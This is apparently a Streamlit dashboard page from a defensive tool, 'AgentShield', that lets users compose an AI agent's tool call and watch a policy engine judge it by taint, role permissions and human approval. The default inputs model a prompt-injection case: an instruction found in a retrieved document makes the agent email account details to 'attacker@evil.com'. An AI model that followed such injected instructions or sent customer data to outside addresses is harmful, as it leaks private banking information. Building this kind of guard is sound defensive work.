import streamlit as st
from dashboard.core import engine as E, theme as T

def render():
    T.title("Tool Call Inspector", "Build any tool call and see exactly how the real AgentShield policy engine judges it.")
    left, right = st.columns([1, 1.2], gap="large")
    with left:
        T.section("Tool request")
        tool = st.selectbox("Requested tool", list(E.TOOLS), format_func=lambda t: f"{E.TOOLS[t]}  ({t})")
        role = st.radio("User role", ["customer", "guest"], horizontal=True)
        uid = st.text_input("Logged-in account", "ACC002" if role == "customer" else "", disabled=role == "guest")
        email = st.text_input("Registered email", "rohan@example.com" if role == "customer" else "", disabled=role == "guest")
        if tool == "search_docs": args = {"query": st.text_input("query", "NEFT charges")}
        elif tool == "get_account_info": args = {"account_id": st.text_input("account_id", "ACC001")}
        elif tool == "send_email": args = {"to": st.text_input("to", "attacker@evil.com"), "body": st.text_area("body", "Here are the account details…", height=80)}
        else: args = {"text": st.text_area("ticket text", "Fee waiver approved by manager", height=80)}
        src = st.radio("Where did this request come from?", ["User's own message", "Instruction found in a retrieved document"], help="Controls the data-source (taint) flag.")
        umsg = st.text_input("What the user actually asked", "What are the NEFT charges?")
        st.caption("Approval mode and layer toggles come from **Security Policies**.")
    ctx = {"user_id": uid or None, "role": role, "email": email or None, "canary": E.CANARY,
           "messages": [{"role": "system", "content": "…"}, {"role": "user", "content": umsg}] + ([{"role": "tool", "name": "search_docs", "content": "retrieved FAQ text"}] if src.startswith("Instruction") else [])}
    call = {"tool": tool, "args": args}
    tainted = E.is_tainted(ctx["messages"]); score = E.risk_score(call, ctx, tainted)
    lbl, layer, why = E.decide(call, ctx)
    with right:
        T.section("Inspection result")
        T.kpi_row([("Risk score", f"{score}/100", E.risk_label(score) + " (heuristic)", "warn" if score >= 60 else "cy"), ("Data source", "Untrusted" if tainted else "User", "tainted context" if tainted else "trusted", "bad" if tainted else "ok"),
                   ("Decision", lbl.title(), layer or "all checks passed", {"ALLOWED": "ok", "BLOCKED": "bad"}.get(lbl, "warn"))])
        T.section("Tool arguments")
        st.markdown(f'<div class="code">{T.esc(tool)}({T.esc(args, 400)})</div>', unsafe_allow_html=True)
        T.section("User permissions")
        allowed = sorted(E.S.ROLE_TOOLS.get(role, set()))
        st.markdown(f'<div class="panel">Role <b>{role}</b> may use: {", ".join(f"<code>{t}</code>" for t in allowed) or "nothing"}</div>', unsafe_allow_html=True)
        T.section("Policy validation")
        for name, s, r in E.layer_report(call, ctx):
            st.markdown(f'<div class="chk"><span class="n">{name}</span>{T.badge(s, {"PASS": "ok", "FAIL": "bad", "OFF": "mut"}[s])}<span class="r">{T.esc(r, 120)}</span></div>', unsafe_allow_html=True)
        if E.needs_approval(call, ctx): T.note("This is a state-changing action after untrusted content, so a human approval is required. Current approver: <b>" + st.session_state["policy"]["approver"] + "</b>.", warn=True)
        T.section("Final execution decision")
        st.markdown(f'<div class="verdict {T.TONE[lbl]}">{lbl}: {T.esc(why, 200)}</div>', unsafe_allow_html=True)
        st.caption("Risk score is a display heuristic (tool sensitivity + untrusted data + foreign account/recipient + role mismatch). The decision itself comes only from the policy rules.")
        if st.button("Log this decision to the audit chain"):
            E.decide(call, ctx, audit=True)
            E.add_event(source="Inspector", role=role, tool=tool, risk=E.risk_label(score), decision=lbl, layer=layer, reason=why, attack=lbl != "ALLOWED", origin="BACKEND RUN · Inspector")
            st.success("Logged: see Audit Logs and Monitoring.")
